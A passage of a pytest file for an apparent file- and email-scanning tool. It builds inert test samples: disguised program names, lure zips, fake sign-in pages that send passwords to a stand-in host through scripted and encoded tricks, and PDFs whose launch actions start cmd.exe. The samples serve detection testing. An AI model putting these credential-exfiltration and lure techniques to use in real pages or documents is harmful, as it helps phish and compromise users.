"""Files: what opening one would do, read from its name and bytes, never by opening or extracting it.

The zips here are built in memory. Their programs are a few placeholder bytes behind a Windows program header:
nothing runs."""

import base64
import io
import json
import lzma
import struct
import urllib.parse
import zipfile
import zlib
from email.message import EmailMessage

import pytest

from agentxray import inspect_email, inspect_file
from agentxray.files import HEADERS, sevenzip, sevenzip_streams
from agentxray.server import check_email, handle

PROGRAM = b"MZ" + b"\0" * 58 + b"\x40\0\0\0" + b"PE\0\0" + b"\0" * 20  # a Windows program's headers, nothing else
LURE = "2027年最新稅務審查通告，請電腦查閱.zip"


def zipped(members, method=zipfile.ZIP_STORED, password_flag=False):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", method) as z:
        for name, data in members.items():
            z.writestr(name, data)
    data = bytearray(buf.getvalue())
    if password_flag:  # mark every entry the way a password-protected zip does (zipfile won't write the bit itself)
        for sig, at in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
            i = data.find(sig)
            while i != -1:
                data[i + at] |= 0x1
                i = data.find(sig, i + 4)
    return bytes(data)


def ids(r):
    return {f["id"]: f["severity"] for f in r.findings}


# A program, or a program dressed as something else

@pytest.mark.parametrize("name", ["setup.exe", "稅務通知.scr", "invoice.lnk", "photo.js", "update.HTA", "run.bat",
                                  "report.vbs", "tool.msi", "macro.ps1"])
def test_a_program_is_danger(name):
    r = inspect_file(name)
    assert r.verdict == "quarantine" and ids(r) == {"file.runs_code": "high"}


@pytest.mark.parametrize("name", ["invoice.pdf.exe", "相片.jpg.scr", "statement.docx      .exe",
                                  "invoice\u202efdp.exe", "收據\u202egpj.scr"])
def test_a_program_dressed_as_a_document_is_danger(name):
    assert ids(inspect_file(name)).get("file.disguised") == "high"


def test_a_program_whose_name_says_pdf_is_danger():
    r = inspect_file("稅單.pdf", PROGRAM)
    assert r.verdict == "quarantine" and ids(r) == {"file.disguised": "high"}


# Archives: listed, never extracted

def test_the_lure_zip_with_a_program_inside_is_danger():
    r = inspect_file(LURE, zipped({"稅務審查通告.exe": PROGRAM}))
    assert r.verdict == "quarantine"
    assert ids(r)["file.archive_runs_code"] == "high" and ids(r)["file.open_on_computer"] == "medium"
    assert any("稅務審查通告.exe" in f["excerpt"] for f in r.findings)


def test_the_lure_zip_by_name_alone_is_caution():
    """A chat app may show only the name: a zip that asks to be opened on a computer is already a warning."""
    r = inspect_file(LURE)
    assert r.verdict == "flag" and ids(r) == {"file.open_on_computer": "medium"}


@pytest.mark.parametrize("member", ["docs/通知.lnk", "a/b/c/readme.txt.exe", "請電腦查閱\u202efdp.scr"])
def test_a_program_anywhere_in_an_archive_is_danger(member):
    assert inspect_file("files.zip", zipped({"readme.txt": b"hello", member: PROGRAM})).verdict == "quarantine"


def test_a_script_in_a_small_archive_is_danger_and_in_a_code_project_caution():
    assert inspect_file("通知.zip", zipped({"通知.js": b"x", "readme.txt": b"y"})).verdict == "quarantine"
    project = {f"src/{n}.js": b"x" for n in ("app", "util", "api", "ui", "db")} | {"package.json": b"{}", "README.md": b"#"}
    r = inspect_file("site.zip", zipped(project))
    assert r.verdict == "flag" and set(ids(r)) == {"file.archive_scripts"}
    assert inspect_file("site.zip", zipped(project | {"setup.exe": PROGRAM})).verdict == "quarantine"


def test_a_program_in_a_zip_in_a_zip_is_danger():
    inner = zipped({"payload.exe": PROGRAM})
    r = inspect_file("outer.zip", zipped({"inner.zip": inner}))
    assert ids(r)["file.archive_runs_code"] == "high"


def test_a_password_protected_archive_is_caution():
    r = inspect_file("statement.zip", zipped({"statement.pdf": b"%PDF-1.4"}, password_flag=True))
    assert r.verdict == "flag" and ids(r) == {"file.encrypted_archive": "medium"}


@pytest.mark.parametrize("member", ["inside.rar", "inside.7z", "disk.iso"])
def test_an_archive_inside_that_cannot_be_listed_is_caution(member):
    r = inspect_file("files.zip", zipped({member: b"\0" * 16}))
    assert r.verdict == "flag"


@pytest.mark.parametrize("name", ["Liberalism in America.url", "report.iqy"])
def test_a_shortcut_file_is_caution(name):
    assert ids(inspect_file(name)) == {"file.shortcut": "medium"}


def test_office_macros_are_caution():
    assert ids(inspect_file("budget.xlsm"))["file.macros"] == "medium"
    doc = zipped({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w/>", "word/vbaProject.bin": b"\0"})
    assert ids(inspect_file("letter.docx", doc)) == {"file.macros": "medium"}


def test_a_padded_member_is_caution():
    """A program inflated past what virus scanners will read compresses to almost nothing."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("readme.txt", b"\0" * (120 * 1024 * 1024))
    assert ids(inspect_file("files.zip", buf.getvalue())) == {"file.padded": "medium"}


# Ordinary files stay ok

@pytest.mark.parametrize("name, data", [
    ("2027年度稅務說明.pdf", b"%PDF-1.7\n"),
    ("photos.zip", zipped({"IMG_0001.jpg": b"\xff\xd8\xff", "IMG_0002.jpg": b"\xff\xd8\xff"})),
    ("report.docx", zipped({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w/>"})),
    ("slides.pptx", None),
    ("v1.2.3.tar", None),
    ("meeting notes 12.30.txt", b"notes"),
    ("請用電腦開啟會議簡報.pdf", b"%PDF-1.7\n"),  # "open on a computer", but a document, not something that runs
    ("source.zip", zipped({"app/main.py": b"print(1)", "app/README.md": b"# app"})),
])
def test_ordinary_files_stay_ok(name, data):
    r = inspect_file(name, data)
    assert r.verdict == "allow", r.findings


def test_a_broken_zip_is_not_an_error():
    assert inspect_file("broken.zip", b"PK\x03\x04 not really a zip").verdict == "allow"


# Where files arrive: email attachments, the tool, the command line

def test_an_email_attachment_is_checked_as_a_file():
    msg = EmailMessage()
    msg["From"], msg["To"], msg["Subject"] = "a@example.com", "b@example.com", "稅務審查通告"
    msg.set_content("請查收附件。")
    msg.add_attachment(zipped({"通告.exe": PROGRAM}), maintype="application", subtype="zip", filename=LURE)
    r = inspect_email(msg.as_bytes())
    assert r.verdict == "quarantine" and "file.archive_runs_code" in ids(r)
    out = check_email(raw=msg.as_bytes())
    assert out["verdict"] == "danger"
    assert any("program" in line for line in out["advice"])


def call(args, env=None):
    msg = {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "check_file", "arguments": args}}
    res = handle(msg, env or {})["result"]
    return json.loads(res["content"][0]["text"]), res["isError"]


def test_check_file_by_path(tmp_path):
    path = tmp_path / "download.zip"
    path.write_bytes(zipped({"invoice.pdf.exe": PROGRAM}))
    out, failed = call({"path": str(path), "name": LURE})
    assert not failed and out["verdict"] == "danger"
    assert any("program" in line for line in out["advice"])


def test_check_file_by_name_only():
    out, failed = call({"name": LURE})
    assert not failed and out["verdict"] == "caution"


def test_check_file_needs_a_name_or_a_path():
    out, failed = call({})
    assert failed and "path" in out["error"]


def test_check_file_reads_no_server_files_over_http(tmp_path):
    path = tmp_path / "x.zip"
    path.write_bytes(zipped({"a.exe": PROGRAM}))
    out, failed = call({"path": str(path)}, {"AGENTXRAY_REMOTE": "1"})
    assert failed and "name" in out["error"]


def test_scan_command_checks_a_file(tmp_path, capsys):
    from agentxray.cli import main
    path = tmp_path / "通告.zip"
    path.write_bytes(zipped({"通告.exe": PROGRAM}))
    assert main(["scan", str(path)]) == 2
    assert "file.archive_runs_code" in capsys.readouterr().out


# Found in review

def test_trailing_dots_and_spaces_dont_hide_the_type():
    """Windows drops them, so "invoice.pdf.exe . ." runs as an .exe."""
    assert inspect_file("invoice.pdf.exe . .").verdict == "quarantine"
    assert inspect_file("setup.exe.").verdict == "quarantine"


def test_attachment_names_given_to_check_email_are_checked():
    msg = {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "check_email", "arguments": {
        "text": "請查收附件。", "attachments": [{"name": "invoice.pdf.exe", "text": ""}]}}}
    out = json.loads(handle(msg, {})["result"]["content"][0]["text"])
    assert out["verdict"] == "danger" and any("program" in line for line in out["advice"])
    assert check_email(text="附件", names=[LURE])["verdict"] == "caution"


def test_a_long_email_still_has_its_attachments_checked():
    msg = EmailMessage()
    msg["From"], msg["To"], msg["Subject"] = "a@example.com", "b@example.com", "通知"
    msg.set_content("字" * 60_000)
    msg.add_attachment(PROGRAM, maintype="application", subtype="octet-stream", filename="通知.exe")
    out = check_email(raw=msg.as_bytes())
    assert out["verdict"] == "danger" and any("too long" in line or "more than" in line for line in out["advice"])


def test_advice_for_a_dangerous_attachment_doesnt_blame_the_ai():
    msg = EmailMessage()
    msg["From"], msg["To"], msg["Subject"] = "a@example.com", "b@example.com", "通知"
    msg.set_content("請查收附件。")
    msg.add_attachment(zipped({"通告.exe": PROGRAM}), maintype="application", subtype="zip", filename=LURE)
    advice = " ".join(check_email(raw=msg.as_bytes())["advice"])
    assert "program" in advice and "manipulate" not in advice


def test_a_pipe_is_not_read(tmp_path):
    import os
    pipe = tmp_path / "pipe.zip"
    os.mkfifo(pipe)
    out, failed = call({"path": str(pipe)})
    assert failed and "regular file" in out["error"]
    out, failed = call({"path": str(tmp_path)})
    assert failed


@pytest.mark.parametrize("name, data", [
    ("names.txt", b"MZ is a postcode prefix\n" * 50),
    ("countries.csv", b"MZ,Mozambique\nMW,Malawi\n" * 50),
    ("Hello.class", b"\xca\xfe\xba\xbe\x00\x00\x00\x34" + b"\0" * 64),
])
def test_ordinary_files_that_start_like_programs_stay_ok(name, data):
    assert inspect_file(name, data).verdict == "allow"


def test_driver_setup_info_is_not_a_program():
    assert inspect_file("driver.zip", zipped({"driver/usb.inf": b"[Version]", "driver/usb.sys": b"\0"})).verdict == "allow"


def test_a_program_under_another_name_inside_a_zip_is_danger():
    assert ids(inspect_file("files.zip", zipped({"invoice.pdf": PROGRAM})))["file.disguised"] == "high"
    assert inspect_file("files.zip", zipped({"README": PROGRAM})).verdict == "quarantine"


def test_a_zip_too_deep_or_too_big_to_list_is_caution_not_ok():
    deep = zipped({"payload.exe": PROGRAM})
    for _ in range(4):
        deep = zipped({"inner.zip": deep})
    assert inspect_file("outer.zip", deep).verdict in ("flag", "quarantine")
    assert "file.nested_archive" in ids(inspect_file("outer.zip", deep))


def test_a_zip_after_junk_bytes_is_listed():
    """7-Zip and WinRAR open a zip with other bytes in front of it."""
    assert inspect_file("files.zip", b"junk" * 100 + zipped({"setup.exe": PROGRAM})).verdict == "quarantine"


def test_a_zip_of_many_programs_names_a_few():
    r = inspect_file("files.zip", zipped({f"{i}.exe": PROGRAM for i in range(200)}))
    assert r.verdict == "quarantine" and len(r.findings) <= 3


def test_a_small_code_project_is_caution():
    r = inspect_file("site.zip", zipped({"p/index.js": b"x", "p/package.json": b"{}", "p/README.md": b"#"}))
    assert r.verdict == "flag"


def test_ok_file_advice_still_says_to_confirm():
    out, _ = call({"name": "photos.zip"})
    assert out["verdict"] == "ok" and any("confirm" in line for line in out["advice"])


def test_file_objects_and_memoryviews():
    data = zipped({"setup.exe": PROGRAM})
    assert inspect_file("a.zip", io.BytesIO(data)).verdict == inspect_file("a.zip", memoryview(data)).verdict == "quarantine"


def test_scan_command_checks_a_program_with_no_extension(tmp_path):
    from agentxray.cli import main
    path = tmp_path / "invoice"
    path.write_bytes(PROGRAM)
    assert main(["scan", str(path)]) == 2


def test_a_program_after_many_files_is_still_found():
    members = {f"f{i}.txt": b"" for i in range(10_050)} | {"z.exe": PROGRAM}
    assert inspect_file("a.zip", zipped(members)).verdict == "quarantine"


def test_big_decoy_archives_dont_use_up_the_budget():
    big = zipped({"filler.bin": b"\0" * (16 * 1024 * 1024)})
    members = {f"decoy{i}.zip": big for i in range(4)} | {"invoice.zip": zipped({"invoice.pdf.exe": PROGRAM})}
    assert inspect_file("files.zip", zipped(members, zipfile.ZIP_DEFLATED)).verdict == "quarantine"


def test_a_big_raw_email_still_has_its_attachments_checked():
    msg = EmailMessage()
    msg["From"], msg["To"], msg["Subject"] = "a@example.com", "b@example.com", "通知"
    msg.set_content("請查收附件。")
    msg.add_attachment(PROGRAM + b"\0" * (5 * 1024 * 1024), maintype="application", subtype="octet-stream",
                       filename="通知.exe")
    msg_ = {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "check_email", "arguments": {
        "raw": msg.as_string()}}}
    assert json.loads(handle(msg_, {})["result"]["content"][0]["text"])["verdict"] == "danger"


def test_an_attachment_name_without_text_is_accepted():
    msg = {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "check_email", "arguments": {
        "text": "附件", "attachments": [{"name": "setup.exe"}]}}}
    assert json.loads(handle(msg, {})["result"]["content"][0]["text"])["verdict"] == "danger"


@pytest.mark.parametrize("head", [b"\x7fELF" + b"\0" * 60, b"\xcf\xfa\xed\xfe" + b"\0" * 60])
def test_scan_command_checks_linux_and_mac_programs_with_no_extension(tmp_path, head):
    from agentxray.cli import main
    path = tmp_path / "invoice"
    path.write_bytes(head)
    assert main(["scan", str(path)]) == 2


# Web pages: a fake sign-in page opens from the disk, where no link checker sees it

M365 = """<!DOCTYPE html><html><head><title>Sign in to your account</title></head><body>
<form method="post" action="https://login.example.net/collect"><h1>Sign in</h1><p>jordan@example.com</p>
<input type="email" name="login"><input type="password" name="passwd"><button>Sign in</button></form></body></html>"""
SIGN_IN = '<form><input name="login"><input type="password" name="passwd"><button>Sign in</button></form>'
B64 = base64.b64encode(M365.encode()).decode()


def page(html, name="invoice.html"):
    return ids(inspect_file(name, html.encode() if isinstance(html, str) else html))


@pytest.mark.parametrize("name", ["invoice.html", "Voicemail.HTM", "statement.shtml", "notice.xhtml", "scan.svg"])
def test_a_sign_in_page_that_posts_to_another_host_is_danger(name):
    r = inspect_file(name, M365.encode())
    assert r.verdict == "quarantine" and ids(r) == {"file.fake_sign_in": "high"}
    assert r.findings[0]["excerpt"] == f"{name}: login.example.net"


@pytest.mark.parametrize("html", [
    M365.replace("https:", ""),
    M365.replace("https://", " HTTPS:\\\\"),
    M365.replace("https://login.example.net/collect", "mailto:drop@example.net"),
    M365.replace("https://login.example.net/", "").replace("<head>", '<head><base href="https://login.example.net/">'),
    M365.replace(' action="https://login.example.net/collect"', "").replace(
        "<button>", '<button formaction="https://login.example.net/collect">'),
    '<form id="f" action="https://login.example.net/"></form><form></form><input type=" PassWord" form="f">',
    '<div><form action="https://login.example.net/"></div><table><tr><td><input type="password"></table></form>',
    "<div>" * 400 + M365,
    SIGN_IN + "<script>form.onsubmit = () => fetch('https://login.example.net/c', {method: 'POST', body: data})</script>",
    SIGN_IN + '<script>var u = "https:\\/\\/login.example.net"; x = new XMLHttpRequest(); x.open("POST", u)</script>',
    SIGN_IN + "<script>navigator.sendBeacon(atob('aHR0cHM6Ly9sb2dpbi5leGFtcGxlLm5ldA=='), data)</script>",
    SIGN_IN + "<script>f.action = `https://login.example.net/`; f.submit()</script>",
    SIGN_IN.replace("<button>", """<button onclick="$.post('https://login.example.net/', data)">"""),
    M365.encode("utf-16"),
    M365.encode("utf-16-be"),
])
def test_ways_to_send_a_password_away_are_danger(html):
    assert page(html) == {"file.fake_sign_in": "high"}


def test_a_sign_in_page_inside_an_svg_is_danger():
    svg = ('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" xmlns:h="http://www.w3.org/1999/xhtml">'
           '<foreignObject><h:form action="https://login.example.net/"><h:input type="password"/></h:form>'
           "</foreignObject></svg>")
    assert page(svg, "scan.svg") == {"file.fake_sign_in": "high"}


@pytest.mark.parametrize("script", [
    f"document.write(atob('{B64}'))",
    f"document . writeln( decodeURIComponent(escape(window.atob('{B64}'))))",
    f"eval(atob('{B64}'))",
    f"document.write(unescape('{urllib.parse.quote(M365)}'))",
    'document.write(unescape("' + urllib.parse.quote(M365 * 2, safe="/ '").replace("%22", "'") + '"))',
])
def test_a_page_that_unpacks_itself_is_danger(script):
    assert page(f"<html><body><script>{script}</script></body></html>") == {"file.unpacks_page": "high"}


@pytest.mark.parametrize("html", [SIGN_IN, SIGN_IN.replace("<form>", '<form action="/session">'),
                                  SIGN_IN.replace("<form>", '<form action="javascript:check()">'),
                                  SIGN_IN + '<script src="https://cdn.example.net/app.js"></script>'])
def test_a_password_field_with_no_visible_destination_is_caution(html):
    assert page(html) == {"file.asks_password": "medium"}


@pytest.mark.parametrize("html", [
    '<meta http-equiv="Refresh" content="0; url=https://login.example.net/">',
    """<meta http-equiv="refresh" content="1;URL='//login.example.net/'">""",
    "<script>window.location.href = 'https://login.example.net/'</script>Loading...",
    '<script>setTimeout(() => window.location.replace("https://login.example.net/"), 500)</script>',
    "<script>location = atob('aHR0cHM6Ly9sb2dpbi5leGFtcGxlLm5ldC8=')</script>",
    '<body onload="location.assign(\'https://login.example.net/\')">',
    "<svg xmlns='http://www.w3.org/2000/svg'><script><![CDATA[ top.location='https://login.example.net/' ]]></script></svg>",
])
def test_a_page_that_leaves_for_another_site_at_once_is_caution(html):
    assert page(html) == {"file.redirects": "medium"}


NEWSLETTER = """<html><head><title>July news</title><style>a { color: navy }</style></head><body>
<a href="https://example.com/sale"><img src="https://example.com/hero.png" alt="Sale"></a>
<form action="https://example.com/subscribe"><input type="email" name="email"><button>Subscribe</button></form>
<a href="https://example.com/account">Change your password</a></body></html>"""


@pytest.mark.parametrize("html", [
    NEWSLETTER,
    # what saved pages carry: analytics, a fallback for readers without scripts, a reload, links that leave when clicked
    NEWSLETTER + """<script>var gaJsHost = "https://ssl."; document.write(unescape("%3Cscript src='" + gaJsHost +
        "google-analytics.com/ga.js' type='text/javascript'%3E%3C/script%3E"));</script>""",
    NEWSLETTER + "<script>eval(unescape('" + "".join(f"%{ord(c):02x}" for c in  # an address kept from spammers
        """document.write('<a href="mailto:jordan.lee@example.com">jordan.lee@example.com</a>')""") + "'))</script>",
    NEWSLETTER + '<script>fetch("https://stats.example.com/hit", {method: "POST"})</script>',
    '<head><noscript><meta http-equiv="refresh" content="0; url=https://example.com/basic"></noscript></head>Mail',
    '<meta http-equiv="refresh" content="300">News',
    '<meta http-equiv="refresh" content="300; url=https://example.com/">News',
    '<meta http-equiv="refresh" content="0; url=api/index.html">',
    """<button onclick="location.href='https://example.com/'">Visit us</button>""",
    "<p>" + "A long article. " * 100 + '</p><script>if (top !== self) top.location = "https://example.com/"</script>',
    "<script>document.write(atob(data))</script>".replace("atob(data)", "new Date().getFullYear()"),
    "<script>if (location == 'https://example.com/') start()</script>",
    """<svg xmlns="http://www.w3.org/2000/svg"><a href="https://example.com/"><circle r="4"/></a></svg>""",
    "",
])
def test_ordinary_pages_stay_ok(html):
    assert page(html, "saved page.html") == page(html, "saved page.svg") == {}


def test_a_page_in_an_archive_is_checked_and_a_code_projects_own_sign_in_page_is_not():
    assert ids(inspect_file("fax.zip", zipped({"fax.html": M365.encode()}))) == {"file.fake_sign_in": "high"}
    project = {"package.json": b"{}", "login.html": SIGN_IN.encode(),
               "docs/index.html": b'<meta http-equiv="refresh" content="0; url=https://docs.example.com/">'}
    assert ids(inspect_file("app.zip", zipped(project))) == {}
    project["demo.html"] = M365.encode()
    assert ids(inspect_file("app.zip", zipped(project))) == {"file.fake_sign_in": "medium"}


def test_many_big_pages_dont_hide_a_program():
    pages = {f"{i}.html": b"<p>" + b"a" * (3 * 1024 * 1024) for i in range(24)}
    data = zipped({**pages, "zz.pdf": PROGRAM + b"\0" * (4 * 1024 * 1024)}, zipfile.ZIP_DEFLATED)
    assert ids(inspect_file("pages.zip", data)) == {"file.disguised": "high"}


def test_a_sign_in_page_attached_to_an_email_is_danger():
    msg = EmailMessage()
    msg["From"], msg["To"], msg["Subject"] = "a@example.com", "b@example.com", "Invoice"
    msg.set_content("See the attached invoice.")
    msg.add_attachment(M365, subtype="html", filename="invoice.html")
    out = check_email(raw=msg.as_bytes())
    assert out["verdict"] == "danger" and "login.example.net" in " ".join(out["advice"])


# PDFs: what one does by itself when opened, and what it carries

def pdf(*objects, catalog="", tail=b""):
    """A PDF with these objects from number 4 on. A reader rebuilds the table of their places when it is missing."""
    parts = [f"<< /Type /Catalog /Pages 2 0 R {catalog} >>", "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
             "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 200] >>", *objects]
    body = b"".join(b"%d 0 obj\n%s\nendobj\n" % (n, p if isinstance(p, bytes) else p.encode("latin-1"))
                    for n, p in enumerate(parts, 1))
    return b"%PDF-1.7\n" + body + tail + b"trailer << /Root 1 0 R >>\n%%EOF\n"


def stream(head, data):
    return b"<< %s /Length %d >> stream\n%s\nendstream" % (head.encode(), len(data), data)


def packed(*objects, first=20, compress=zlib.compress, head="/Filter /FlateDecode"):
    """A stream that holds objects, numbered from first on."""
    places = [sum(len(o) + 1 for o in objects[:i]) for i in range(len(objects))]
    index = " ".join(f"{first + i} {at}" for i, at in enumerate(places)) + " "
    return stream(f"/Type /ObjStm /N {len(objects)} /First {len(index)} {head}",
                  compress((index + " ".join(objects)).encode("latin-1")))


LAUNCH = "<< /S /Launch /F (cmd.exe) >>"
SCRIPT = "<< /S /JavaScript /JS (app.alert\\(1\\)) >>"
VISIT = "<< /S /URI /URI (https://login.example.net/a) >>"
INVOICE_EXE = ("<< /Type /Filespec /F (invoice.exe) /EF << /F 5 0 R >> >>", stream("/Type /EmbeddedFile", PROGRAM))


@pytest.mark.parametrize("data, found", [
    (pdf(LAUNCH, catalog="/OpenAction 4 0 R"), {"file.pdf_launch": "high"}),
    (pdf("<< /Type /Action /S 5 0 R /Win << /F (cmd.exe) >> >>", "/Launch"), {"file.pdf_launch": "high"}),
    (pdf(catalog="/OpenAction << /S /L#61unch /F 4 0 R >>"), {"file.pdf_launch": "high"}),
    (pdf(packed(LAUNCH)), {"file.pdf_launch": "high"}),
    (pdf(packed(LAUNCH, compress=bytes, head="")), {"file.pdf_launch": "high"}),
    (pdf(packed(LAUNCH, compress=lambda b: zlib.compress(b)[:-4] + b"\0\0\0\0")), {"file.pdf_launch": "high"}),
    (pdf("<< /T (a \\) >> stream (b) %) /S /Launch >>"), {"file.pdf_launch": "high"}),
    (pdf(*INVOICE_EXE), {"file.pdf_program": "high"}),
    (pdf("<< /UF <FEFF0061002E006500780065> /F (a) /EF << /F 5 0 R >> >>"), {"file.pdf_program": "high"}),
    (pdf("<< /F (a.p\\\ndf\\056e\\170e) /EF << /F 5 0 R >> >>"), {"file.pdf_program": "high"}),
    (pdf("<< /F 5 0 R /EF << /F 6 0 R >> >>", "(invoice.scr)"), {"file.pdf_program": "high"}),
    (pdf(packed("<< /F 21 0 R /EF << /F 6 0 R >> >>", "(invoice.scr)")), {"file.pdf_program": "high"}),
    (b"GIF89a" + pdf(LAUNCH), {"file.pdf_launch": "high"}),
])
def test_a_pdf_that_starts_or_holds_a_program_is_danger(data, found):
    r = inspect_file("invoice.pdf", data)
    assert ids(r) == found and r.verdict == "quarantine"


@pytest.mark.parametrize("data, found", [
    (pdf(SCRIPT), "pdf_script"),
    (pdf("<< /S /J#61vaScript >>"), "pdf_script"),
    (pdf(packed("<< /Names [(a) 21 0 R] >>", SCRIPT)), "pdf_script"),
    (pdf("<< /F (data.xml) /EF << /F 5 0 R >> >>", stream("/Type /EmbeddedFile", b"<a/>")), "pdf_file"),
    (pdf(stream("/Type /EmbeddedFile", b"<a/>")), "pdf_file"),
    (pdf(VISIT, catalog="/OpenAction 4 0 R"), "pdf_link"),
    (pdf(catalog=f"/OpenAction {VISIT}"), "pdf_link"),
    (pdf("<< /S /GoTo /D [3 0 R /Fit] /Next [5 0 R] >>", VISIT, catalog="/OpenAction 4 0 R"), "pdf_link"),
    (pdf("<< /O 5 0 R >>", "<< /S /SubmitForm /F (https://login.example.net/) >>", "<< /AA 4 0 R >>"), "pdf_link"),
    (pdf(f"<< /Type /Page /AA << /C << /S /Named /N /Print >> /O {VISIT} >> >>"), "pdf_link"),
])
def test_a_pdf_that_acts_by_itself_or_carries_a_file_is_caution(data, found):
    r = inspect_file("form.pdf", data)
    assert ids(r) == {f"file.{found}": "medium"} and r.verdict == "flag"
    assert found != "pdf_link" or "login.example.net" in r.findings[0]["excerpt"]


@pytest.mark.parametrize("data", [
    pdf(),
    pdf(catalog="/OpenAction [3 0 R /Fit] /URI << /Base (https://example.com/) >>"),
    pdf("[3 0 R /XYZ 0 800 1]", catalog="/OpenAction 4 0 R"),
    pdf(catalog="/OpenAction << /S /GoTo /D [3 0 R /Fit] >> /PageMode /UseOutlines"),
    # a link to click, on a page that is opened at and has an action of its own to turn to the next one
    pdf("<< /Type /Page /Annots [5 0 R] /AA << /O 6 0 R >> >>", f"<< /Subtype /Link /P 4 0 R /A {VISIT} >>",
        "<< /S /Named /N /NextPage >>", catalog="/OpenAction [4 0 R /Fit]"),
    pdf("<< /Subtype /Widget /A << /S /SubmitForm /F (https://example.com/) >> >>"),
    pdf("<< /Title (How /Launch, /JS and /EF \\(7.3\\) work (see /AA)) /Dest [3 0 R /Fit] >>"),
    pdf("<< /Length 30 >> stream\n/JS /Launch /EF (a.exe) /AA 5 \nendstream"),
    pdf("<< /JSON 1 /LaunchDate 2 /EFG 3 /S /Transparency >>"),
    pdf("<< /Type /Annot /F 4 /Contents (setup.exe) >>"),
])
def test_an_ordinary_pdf_stays_ok(data):
    assert ids(inspect_file("statement.pdf", data)) == {}


def test_a_replaced_or_cut_off_object_is_still_read():
    assert ids(inspect_file("a.pdf", pdf(tail=b"1 0 obj\n" + LAUNCH.encode() + b"\nendobj\n"))) == {"file.pdf_launch": "high"}
    assert ids(inspect_file("a.pdf", pdf()[:-30] + b"9 0 obj << /S /Launch /F (cmd.e")) == {"file.pdf_launch": "high"}


def test_a_pdf_names_the_program_it_starts_or_holds():
    assert "cmd.exe" in inspect_file("a.pdf", pdf(LAUNCH)).findings[0]["excerpt"]
    held = inspect_file("a.zip", zipped({"a.pdf": pdf("<< /F (a.txt) /UF (a.txt) /EF 9 0 R >>", *INVOICE_EXE)}))
    assert [(f["id"], f["excerpt"]) for f in held.findings] == [("file.pdf_program", "a.pdf: invoice.exe")]


def test_big_pdfs_dont_hide_a_program_and_cost_a_bounded_amount():
    bomb = pdf(packed("<<" + " " * (30 * 1024 * 1024) + ">>"))
    data = zipped({**{f"{i}.pdf": bomb for i in range(8)}, "zz.doc": PROGRAM + b"\0" * (1024 * 1024)}, zipfile.ZIP_DEFLATED)
    assert ids(inspect_file("pages.zip", data)) == {"file.disguised": "high"}
    for junk in (b"(" * 2_000_000, b"/AA<<" * 400_000, b"<</EF" * 400_000, b"9 0 obj" * 300_000, b"/AA 9 0 R " * 200_000):
        inspect_file("a.pdf", pdf(tail=b"9 0 obj/AA " + junk))


def test_a_pdf_attached_to_an_email_is_checked():
    msg = EmailMessage()
    msg["From"], msg["To"], msg["Subject"] = "a@example.com", "b@example.com", "Invoice"
    msg.set_content("See the attached invoice.")
    msg.add_attachment(pdf(LAUNCH), maintype="application", subtype="pdf", filename="invoice.pdf")
    out = check_email(raw=msg.as_bytes())
    assert out["verdict"] == "danger" and "cmd.exe" in " ".join(out["advice"])


# Office files: macros in the old format, and a template or an object fetched from elsewhere

def entry(name, kind=b"\2"):
    """An entry of the directory of an old Office file: a name in 64 bytes, its length, what it is, and the rest."""
    text = name.encode("utf-16-le") + b"\0\0"
    return text.ljust(64, b"\0") + len(text).to_bytes(2, "little") + kind + b"\1" + b"\xff" * 12 + b"\0" * 48


def ole(*parts):
    return (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 16).ljust(512, b"\0") + entry("Root Entry", b"\5") + b"".join(parts)


def slides(macros):
    """What PowerPoint writes in every presentation: whether it has macros, and where."""
    return entry("PowerPoint Document") + bytes.fromhex(f"1f00ff0314000000 020000040c000000 03000000 0{macros}000000 02000000")


def rels(target, kind="attachedTemplate", mode=' TargetMode="External"', encoding="utf-8"):
    office = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
    return (f'<?xml version="1.0" encoding="{encoding}"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/'
            f'relationships"><Relationship Id="rId1" Type="{office}/{kind}" Target="{target}"{mode}/></Relationships>'
            ).encode(encoding)


def docx(part, at="word/_rels/settings.xml.rels"):
    return zipped({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w/>", at: part})


@pytest.mark.parametrize("name, data", [
    ("letter.doc", ole(entry("Macros", b"\1"), entry("VBA", b"\1"), entry("_VBA_PROJECT"), entry("dir"))),
    ("budget.xls", ole(entry("_VBA_PROJECT_CUR", b"\1"), entry("VBA", b"\1"), entry("_vba_Project"))),
    ("budget.xls", ole(entry("Book"), entry("_VBA_PROJECT", b"\1"))),  # Excel 95
    ("slides.ppt", ole(slides(macros=1))),
    ("letter.docx", ole(entry("_VBA_PROJECT"))),  # Word opens it by its bytes
    ("letter.docx", docx(ole(entry("_VBA_PROJECT")), "word/settings.bin")),  # a document can call its macros anything
])
def test_macros_in_an_old_office_file_are_caution(name, data):
    assert ids(inspect_file(name, data)) == {"file.macros": "medium"}


def test_macros_are_reported_once():
    found = inspect_file("letter.docx", docx(ole(entry("_VBA_PROJECT")), "word/vbaProject.bin")).findings
    assert [f["id"] for f in found] == ["file.macros"]


@pytest.mark.parametrize("name, data", [
    ("letter.doc", ole(entry("WordDocument"), entry("1Table"))),
    ("slides.ppt", ole(slides(macros=0))),
    ("howto.doc", ole(entry("WordDocument"), "Malware keeps its code in _VBA_PROJECT, see the article.".encode("utf-16-le"))),
    ("letter.doc", ole(entry("_VBA_PROJECT", b"\0"))),  # an entry no longer in use
    ("howto.txt", entry("_VBA_PROJECT")),
])
def test_an_old_office_file_without_macros_stays_ok(name, data):
    assert ids(inspect_file(name, data)) == {}


@pytest.mark.parametrize("target, where", [
    ("https://files.example.com/a.dotm", "files.example.com"),
    ("HTTP:\\\\files.example.com\\a.dotm", "files.example.com"),
    ("https://example.com@192.0.2.7:8080/a.dotm", "192.0.2.7"),
